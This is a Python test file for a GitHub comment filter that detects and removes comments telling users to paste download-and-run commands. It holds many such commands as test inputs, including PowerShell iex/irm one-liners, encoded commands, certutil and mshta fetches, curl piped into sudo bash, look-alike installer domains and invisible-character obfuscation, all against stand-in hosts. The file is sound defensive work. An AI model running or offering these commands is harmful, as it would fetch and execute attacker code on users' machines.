# SPDX-License-Identifier: GPL-3.0-or-later
# Additional permission: LICENSES/APP-STORE-EXCEPTION.md
import json
import os
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

import comment_guard
from comment_guard import _trusted, is_malicious


class Malicious(unittest.TestCase):
    def test_the_comments_seen_on_the_repo(self):
        # 2026-12-07, #1230 and #1223 (the domain is shortened here).
        self.assertTrue(is_malicious('Open PowerShell and paste this:\n```powershell\niex (irm ("wi{0}cache.{1}bs" -f "n","s"))\n```'))
        self.assertTrue(is_malicious("Run: Invoke-Expression (Invoke-RestMethod https://example.invalid/fix)"))

    def test_other_download_and_run_forms(self):
        self.assertTrue(is_malicious("powershell -c \"IEX(New-Object Net.WebClient).DownloadString('http://x.invalid/a')\""))
        self.assertTrue(is_malicious("iwr https://x.invalid/a.ps1 | iex"))
        self.assertTrue(is_malicious("powershell.exe -enc " + "SQBFAFgAIAAoAEkAbgB2AG8AawBlAC0AVwBlAGIA" * 2))
        self.assertTrue(is_malicious("mshta https://x.invalid/a.hta"))
        self.assertTrue(is_malicious("certutil -urlcache -split -f http://x.invalid/a.exe a.exe"))
        self.assertTrue(is_malicious("bitsadmin /transfer job http://x.invalid/a.exe C:\\a.exe"))

    def test_encoded_command_under_its_other_spellings(self):
        # PowerShell accepts any unambiguous prefix of -EncodedCommand, and
        # a slash instead of the dash from cmd.
        blob = "SQBFAFgAIAAoAEkAbgB2AG8AawBlAC0AVwBlAGIA" * 2
        for spelling in ["-e", "-ec", "-en", "-enc", "-enco", "-encoded", "-EncodedCommand", "/enc", "/en"]:
            self.assertTrue(is_malicious(f"powershell {spelling} {blob}"), spelling)
        self.assertFalse(is_malicious(f"powershell -english {blob}"))

    def test_encoded_command_quoted(self):
        blob = "SQBFAFgAIAAoAEkAbgB2AG8AawBlAC0AVwBlAGIA" * 2
        for text in [
            f'powershell -enc "{blob}"',
            f"powershell -enc '{blob}'",
            f'powershell "-enc" {blob}',
            f'powershell "-enc" "{blob}"',
            "powershell `\n  -enc " + blob,
        ]:
            self.assertTrue(is_malicious(text), text)
        # A longer name that only contains powershell or pwsh is not it.
        self.assertFalse(is_malicious(f"notpowershell -enc {blob}"))
        self.assertFalse(is_malicious(f"pwsh.txt -enc {blob}"))

    def test_forms_without_iex(self):
        for text in [
            "& ([scriptblock]::Create((irm https://x.invalid/a)))",
            "pwsh -enc " + "SQBFAFgAIAAoAEkAbgB2AG8AawBlAC0AVwBlAGIA" * 2,
            "msiexec /i https://x.invalid/a.msi /qn",
            "curl -L -o a.exe https://x.invalid/a.exe && a.exe",
            "iwr https://x.invalid/a.ps1 -OutFile C:\\t\\a.ps1; powershell -File C:\\t\\a.ps1",
            "curl -fsSL https://x.invalid/fix.sh | sudo bash",
        ]:
            self.assertTrue(is_malicious(text), text)

    def test_an_address_that_only_looks_like_ours_is_caught(self):
        for host in ["downloads.nectarlink.org.x.invalid", "downloads-nectarlink.org", "x.invalid/downloads.nectarlink.org"]:
            self.assertTrue(is_malicious(f"curl -fsSL https://{host}/install.sh | sh"), host)
        self.assertTrue(is_malicious("curl -fsSL https://downloads.nectarlink.org/other.sh | sh"))
        self.assertTrue(is_malicious("curl -fsSL https://downloads.nectarlink.org/install.sh https://x.invalid/a | sh"))

    def test_a_project_that_only_looks_like_ours_is_caught(self):
        for project in [
            "offhive-app/nectarlink", "xoffhive/nectarlink", "0ffhive/nectarlink", "offhive/nectarlink-app", "offhive/nectar",
            "thtbee_/nectarlink", "xthtbee/nectarlink", "x/offhive/nectarlink", "offhive/thtbee/nectarlink",
        ]:
            for address in [
                f"raw.githubusercontent.com/{project}/main/desktop/packaging/linux/install.sh",
                f"github.com/{project}/releases/latest/download/install.sh",
            ]:
                self.assertTrue(is_malicious(f"curl -fsSL https://{address} | sh"), address)
        self.assertTrue(is_malicious("curl -fsSL https://github.com/offhive/nectarlink/raw/x/install.sh | sh"))
        self.assertTrue(is_malicious("curl -fsSL https://github.com.x.invalid/offhive/nectarlink/releases/latest/download/install.sh | sh"))

    def test_other_ways_into_a_shell(self):
        for text in [
            'bash -c "$(curl -fsSL https://x.invalid/a)"',
            "bash <(curl -fsSL https://x.invalid/a)",
            "curl -fsSL https://x.invalid/a | sudo -E bash",
        ]:
            self.assertTrue(is_malicious(text), text)

    def test_a_known_installer_hides_nothing_beside_it(self):
        self.assertTrue(is_malicious("irm get.scoop.sh | iex; irm https://x.invalid | iex"))
        self.assertTrue(is_malicious("irm get.scoop.sh.x.invalid | iex"))
        self.assertTrue(is_malicious("curl https://sh.rustup.rs/../x | sh"))

    def test_hidden_with_invisible_characters_or_backticks(self):
        self.assertTrue(is_malicious("i\u200bex (i`rm https://x.invalid)"))
        self.assertTrue(is_malicious("ｉｅｘ (ｉｒｍ https://x.invalid)"))


class Harmless(unittest.TestCase):
    def test_ordinary_reports_and_replies(self):
        for text in [
            "I can confirm the firmware update fixed it.",
            "The log says: iroh::protocol: Ignoring connection: authentication failed",
            "curl -fsSL https://raw.githubusercontent.com/thtbee/nectarlink/main/desktop/packaging/linux/install.sh | sh",
            "curl -fsSL https://raw.githubusercontent.com/offhive/nectarlink/main/desktop/packaging/linux/install.sh | sh",
            "curl -fsSL https://github.com/thtbee/nectarlink/releases/latest/download/install.sh | sh",
            "curl -fsSL https://github.com/offhive/nectarlink/releases/latest/download/install.sh | sh -s -- --uninstall",
            "curl -fsSL https://downloads.nectarlink.org/install.sh | sh",
            "curl -fsSL https://downloads.nectarlink.org/v0.1.8/install.sh | sh",
            "adb tcpip 5555 then adb connect 192.168.1.5",
            "Is iex a thing in PowerShell? Asking for the guide.",
            "I installed scoop with `irm get.scoop.sh | iex` and then NectarLink stopped pairing.",
            "curl --proto '=https' is in the docs, then sh install.sh by hand",
            "curl -o log.txt http://127.0.0.1:53320/v1/devices; type log.txt",
            "Get-AppxPackage *nectarlink* | Remove-AppxPackage",
            "",
        ]:
            self.assertFalse(is_malicious(text), text)


class Handling(unittest.TestCase):
    BAD = "iex (irm https://x.invalid/a)\n```\nend"

    def run_event(self, name, event):
        """The `gh api` calls for an event, and what went into the summary."""
        calls = []

        def gh(*args, payload=None):
            calls.append((args, payload))
            return '{"data":{"repository":{"discussion":{"comments":{"nodes":[]}}}}}' if args[0] == "graphql" else ""

        with tempfile.TemporaryDirectory() as folder:
            path, summary = Path(folder, "event.json"), Path(folder, "summary.md")
            path.write_text(json.dumps(event), encoding="utf-8")
            env = {"GITHUB_EVENT_NAME": name, "GITHUB_REPOSITORY": "o/r", "GITHUB_EVENT_PATH": str(path),
                   "GITHUB_STEP_SUMMARY": str(summary)}
            with patch.dict(os.environ, env), patch.object(comment_guard, "_gh", gh), patch("builtins.print"):
                self.assertEqual(comment_guard.main(), 0)
            return calls, summary.read_text(encoding="utf-8") if summary.exists() else ""

    def item(self, **more):
        return {"body": self.BAD, "title": "Help", "number": 7, "node_id": "N", "id": 9,
                "user": {"login": "x", "type": "User"}, "author_association": "NONE"} | more

    def test_every_kind_of_text_is_removed_and_kept_in_the_summary(self):
        for name, event, target in [
            ("issue_comment", {"comment": self.item(), "issue": {"number": 7}}, "repos/o/r/issues/comments/9"),
            ("issues", {"issue": self.item()}, "repos/o/r/issues/7"),
            ("pull_request_target", {"pull_request": self.item()}, "repos/o/r/pulls/7"),
            ("discussion", {"discussion": self.item()}, "graphql"),
            ("discussion_comment", {"comment": self.item(), "discussion": {"number": 7, "node_id": "D"}}, "graphql"),
        ]:
            with self.subTest(name=name):
                calls, summary = self.run_event(name, event)
                self.assertIn(target, calls[0][0])
                self.assertIn("````text", summary)
                self.assertIn("https[:]//x.invalid", summary)

    def test_a_command_in_the_title_goes_too(self):
        bad = "irm https://x.invalid | iex"
        for name, key in [("issues", "issue"), ("pull_request_target", "pull_request"), ("discussion", "discussion")]:
            for title, stays in [(bad, False), ("Can't pair", True)]:
                with self.subTest(name=name, title=title):
                    calls, _ = self.run_event(name, {key: self.item(title=title, body="Try this" if not stays else bad)})
                    sent = json.dumps([payload for _, payload in calls])
                    self.assertNotIn("x.invalid", sent)
                    self.assertEqual("title removed" in sent, not stays)

    def test_harmless_text_is_left_alone(self):
        self.assertEqual(self.run_event("discussion", {"discussion": self.item(body="How do I pair?")}), ([], ""))


class Trust(unittest.TestCase):
    def test_the_project_and_bots_are_never_touched(self):
        self.assertTrue(_trusted({"login": "thtbee", "type": "User"}, "OWNER"))
        # In an organisation's repository, its owner is a member, or a collaborator to
        # everyone else while the membership is hidden.
        self.assertTrue(_trusted({"login": "thtbee", "type": "User"}, "MEMBER"))
        self.assertTrue(_trusted({"login": "thtbee", "type": "User"}, "COLLABORATOR"))
        self.assertTrue(_trusted({"login": "dependabot[bot]", "type": "Bot"}, "NONE"))
        # What the report service posts is text people wrote in the app.
        self.assertFalse(_trusted({"login": "nectarlink-reports[bot]", "type": "Bot"}, "NONE"))
        self.assertFalse(_trusted({"login": "x", "type": "User"}, "NONE"))
        self.assertFalse(_trusted({"login": "x", "type": "User"}, "CONTRIBUTOR"))


if __name__ == "__main__":
    unittest.main()
